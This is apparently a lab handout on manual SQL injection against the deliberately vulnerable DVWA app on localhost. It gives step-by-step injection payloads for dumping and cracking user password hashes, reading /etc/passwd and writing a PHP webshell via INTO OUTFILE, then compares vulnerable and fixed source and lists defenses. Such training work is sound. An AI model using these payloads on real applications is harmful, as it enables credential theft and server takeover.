# Experiment 23 — SQL Injection (Manual, against DVWA)

Prerequisite: DVWA running ([exp22_dvwa.md](exp22_dvwa.md)), Security = **Low**, logged in.

## Target page
`http://127.0.0.1/dvwa/vulnerabilities/sqli/`

The vulnerable query (Low source view):
```php
$id = $_REQUEST['id'];
$query = "SELECT first_name, last_name FROM users WHERE user_id = '$id';";
```

## Step 1 — Confirm injection
Submit `1`. You see one user. Now submit `1' OR '1'='1`:
```
ID: 1' OR '1'='1
First name: admin
Surname: admin
ID: 1' OR '1'='1
First name: Gordon
...
```
Every row dumped → injection confirmed.

## Step 2 — Determine column count
Try `1' ORDER BY 1 -- ` … `1' ORDER BY 3 -- `. The query breaks at 3 → 2 columns.

(Note: in DVWA the SQL comment `-- ` requires the trailing space.)

## Step 3 — UNION SELECT to confirm column types
```
1' UNION SELECT 1,2 -- 
```
Two new rows containing literal `1` and `2`.

## Step 4 — Discover database / version / user
```
1' UNION SELECT database(), version() -- 
1' UNION SELECT current_user(), @@hostname -- 
```

## Step 5 — Enumerate tables and columns
```
1' UNION SELECT table_name, table_schema FROM information_schema.tables WHERE table_schema=database() -- 
```
You'll see tables `guestbook` and `users`.

```
1' UNION SELECT column_name, data_type FROM information_schema.columns WHERE table_name='users' -- 
```

## Step 6 — Dump credentials
```
1' UNION SELECT user, password FROM users -- 
```
Output (default DVWA seed data):
```
admin    5f4dcc3b5aa765d61d8327deb882cf99   <- md5("password")
gordonb  e99a18c428cb38d5f260853678922e03   <- md5("abc123")
1337     8d3533d75ae2c3966d7e0d4fcc69216b   <- md5("charley")
pablo    0d107d09f5bbe40cde404e25cda0f3b7   <- md5("letmein")
smithy   5f4dcc3b5aa765d61d8327deb882cf99   <- md5("password")
```

Crack: `hashcat -m 0 hashes.txt /usr/share/wordlists/rockyou.txt`.

## Step 7 — Read files / write webshell (LOAD_FILE / INTO OUTFILE)
Often blocked by MySQL `secure_file_priv`, but worth trying:
```
1' UNION SELECT LOAD_FILE('/etc/passwd'),2 -- 
1' UNION SELECT "<?php system($_GET['c']);?>", 2 INTO OUTFILE '/var/www/html/dvwa/x.php' -- 
```

## Step 8 — Compare with Medium / High / Impossible source

**Medium** uses `mysqli_real_escape_string` but still inserts `$id` numerically:
```php
$id = mysqli_real_escape_string($GLOBALS["___mysqli_ston"], $_POST['id']);
$query = "SELECT first_name, last_name FROM users WHERE user_id = $id;";
```
No quotes around `$id` → escape is meaningless. Inject `1 OR 1=1`.

**Impossible** uses a **prepared statement**:
```php
$data = $db->prepare('SELECT first_name, last_name FROM users WHERE user_id = (:id) LIMIT 1;');
$data->bindParam(':id', $id, PDO::PARAM_INT);
$data->execute();
```
This is the correct fix.

## Defenses to discuss in your report
- Parameterized / prepared statements (the only universal fix).
- ORM use, but only when you do not concatenate raw input into queries.
- Least-privilege DB account (the web user should not have FILE, GRANT, etc.).
- Strong validation of input *type* (integer where integer expected).
- WAF (e.g. ModSecurity OWASP CRS) as a defense-in-depth — never the only line.
